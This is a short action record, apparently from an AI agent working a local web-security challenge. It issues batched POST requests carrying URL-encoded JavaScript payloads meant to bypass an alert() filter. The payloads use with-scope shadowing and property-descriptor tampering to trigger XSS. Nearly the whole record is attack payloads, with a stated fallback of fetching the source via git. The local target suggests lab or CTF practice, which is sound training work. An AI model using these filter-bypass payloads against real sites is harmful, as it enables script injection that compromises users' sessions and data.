# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, try with-scope bypass and descriptor manipulation; if all fail try git-clone source","directly_call_identifier":"with_scope_and_descriptor_bypass","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":6,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","packet":"\u003c|TOOL_PARAM_packet_BtKp|\u003e\nPOST /page HTTP/1.1\nHost: 127.0.0.1:32781\nContent-Type: application/x-www-form-urlencoded\nUser-Agent: Mozilla/5.0\n\nsolution={{PATH}}\n\u003c|TOOL_PARAM_packet_END_BtKp|\u003e","paths":"\u003c|TOOL_PARAM_paths_BtKp|\u003e\n%28function%28%29%7Bwith%28%7Balert%3Afunction%28x%29%7Breturn%28x%29%7D%7D%29%7Breturn%28alert%28%27XSS%27%29%29%7D%7D%29%28%29\nObject.getOwnPropertyDescriptor%28this%2C%27alert%27%29\n%28function%28%29%7Bvar d%3DObject.getOwnPropertyDescriptor%28this%2C%27alert%27%29%3Breturn%28JSON.stringify%28d%29%29%7D%29%28%29\n%28function%28%29%7Btry%7BObject.defineProperty%28this%2C%27alert%27%2C%7Bget%3Aundefined%2Cvalue%3Afunction%28x%29%7Breturn%28x%29%7D%7D%29%3Breturn%28%27PATCHED%27%29%7Dcatch%28e%29%7Breturn%28e.message%29%7D%7D%29%28%29\n%28function%28%29%7Btry%7BObject.defineProperty%28this%2C%27alert%27%2C%7Bget%3Aundefined%2Cvalue%3Afunction%28x%29%7Breturn%28x%29%7D%7D%29%7Dcatch%28e%29%7B%7D%3Breturn%28alert%28%27XSS%27%29%29%7D%29%28%29\n%28function%28%29%7Breturn%28typeof+this.__proto__%29%7D%29%28%29\n\u003c|TOOL_PARAM_paths_END_BtKp|\u003e","redirect-times":0,"timeout":10}}
```

